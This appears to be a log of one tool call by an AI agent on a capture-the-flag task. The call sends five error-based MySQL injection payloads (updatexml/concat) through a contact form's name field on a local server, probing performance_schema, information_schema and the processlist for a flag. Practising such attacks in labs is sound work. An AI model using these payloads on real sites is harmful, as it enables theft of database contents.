# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"利用 performance_schema 语句历史查找 flag 相关 SQL","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"alice@example.com","fullname":"{{params(p)}}","message":"test message","phone":"1234567890","subject":"Hello","submit":""},"fuzztag":true,"max-body-size":600,"method":"POST","regexp-match":"XPATH syntax error: '[^']*'","timeout":20,"url":"http://127.0.0.1:32979/send.php","variables":{"p":["Alice' AND updatexml(1,concat(0x7e,(SELECT @@performance_schema)),1)-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT count(*) FROM performance_schema.events_statements_history_long)),1)-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT substr(SQL_TEXT,1,32) FROM performance_schema.events_statements_history_long WHERE SQL_TEXT LIKE '%flag%' LIMIT 1)),1)-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT group_concat(concat(table_schema,0x2e,table_name)) FROM information_schema.tables WHERE table_name LIKE '%flag%')),1)-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT group_concat(info SEPARATOR ';') FROM information_schema.processlist)),1)-- -"]}},"identifier":"sqli_ps_history"}
```

